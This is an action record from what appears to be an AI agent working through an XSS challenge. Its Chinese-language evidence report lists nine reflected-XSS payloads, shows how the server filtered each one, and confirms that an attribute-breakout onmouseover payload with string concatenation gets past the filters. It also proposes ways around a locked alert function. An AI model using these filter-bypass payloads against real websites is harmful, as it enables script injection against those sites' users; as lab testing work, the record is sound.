# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## 事件属性与标签注入绕过 HTTP层反射验证结果\n\n### 已确认成功的绕过payload\n\n**Payload #9: `\" onmouseover=alert('X'+'SS') x=\"`**\n- 请求: `GET /page?name=%22+onmouseover%3Dalert%28%27X%27%2B%27SS%27%29+x%3D%22`\n- 响应: 200 OK\n- 反射上下文: `value=\"\" onmouseover=alert('X'+'SS') x=\"\"`\n- 攻击含义: 双引号闭合 `value=\"` 属性 → `onmouseover` 作为新事件处理器注入到 `\u003cinput\u003e` 标签 → `'X'+'SS'` 绕过 `'XSS'` 字面量剥离 → 浏览器渲染后鼠标悬停即执行 `alert('XSS')`\n\n### 各payload过滤结果\n\n| # | Payload | 响应 | 反射结果 | 判定 |\n|---|---------|------|----------|------|\n| 1 | `\u003cimg src=x onerror=alert('XSS')\u003e` | 200 | `mg src=x onerror=alert()\u003e` | FAIL (`\u003ci` stripped + `'XSS'` stripped) |\n| 2 | `\u003csvg/onload=alert('XSS')\u003e` | **500** | Internal Server Error | FAIL (服务端异常) |\n| 3 | `\u003cinput autofocus onfocus=alert('XSS')\u003e` | 200 | `nput autofocus onfocus=alert()\u003e` | FAIL (`\u003ci` stripped + `'XSS'` stripped) |\n| 4 | `\u003cdetails open ontoggle=alert('XSS')\u003e` | 200 | `etails open ontoggle=alert()\u003e` | FAIL (`\u003cd` stripped + `'XSS'` stripped) |\n| 5 | `\u003cmarquee onstart=alert('XSS')\u003e` | 200 | `arquee onstart=alert()\u003e` | FAIL (`\u003cm` stripped + `'XSS'` stripped) |\n| 6 | `\" onmouseover=alert('XSS') x=\"` | 200 | `value=\"\" onmouseover=alert() x=\"\"` | PARTIAL (属性闭合成功但`'XSS'`被剥离) |\n| 7 | `\u003cdetails open ontoggle=alert('X'+'SS')\u003e` | 200 | `etails open ontoggle=alert('X'+'SS')\u003e` | FAIL (`\u003cd` stripped, 无法形成有效标签) |\n| 8 | `\u003cmarquee onstart=alert('X'+'SS')\u003e` | 200 | `arquee onstart=alert('X'+'SS')\u003e` | FAIL (`\u003cm` stripped, 无法形成有效标签) |\n| **9** | **`\" onmouseover=alert('X'+'SS') x=\"`** | **200** | **`value=\"\" onmouseover=alert('X'+'SS') x=\"\"`** | **PASS** |\n\n### 关键发现\n\n- **标签前缀过滤范围比1-3-2更广**: `\u003cd`(details) 和 `\u003cm`(marquee) 也被剥离，不仅限于 `\u003cs`/`\u003ci`/`\u003cb`/`\u003ca`\n- **属性闭合注入是唯一有效路径**: `\"` 未被编码 → 闭合 `value=\"` → 注入新事件属性\n- **字符串拼接 `'X'+'SS'` 绕过字面量过滤器**: 仅精确匹配 `'XSS'` (含引号5字符) 才触发剥离\n- **事件处理器名 (onmouseover/onerror等) 不被过滤**: 过滤器仅针对 `\u003c` + 字母 的标签开头模式\n- **`\u003csvg/onload\u003e` 触发500**: 可能是服务端过滤后的残缺HTML导致headless浏览器解析异常\n\n### 下一步建议\n\npayload #9 已确认HTTP层反射成功，需在浏览器中验证 `onmouseover` 触发时 `alert('X'+'SS')` 是否能绕过 `Object.defineProperty` 锁。若直接 alert 被锁，可尝试 `onmouseover=top['alert']('X'+'SS')` 或 `onmouseover=self['alert']('X'+'SS')`。","identifier":"event_attr_bypass_evidence","next_movements":[{"id":"event_attr_tag_injection_bypass","op":"done"}]}
```

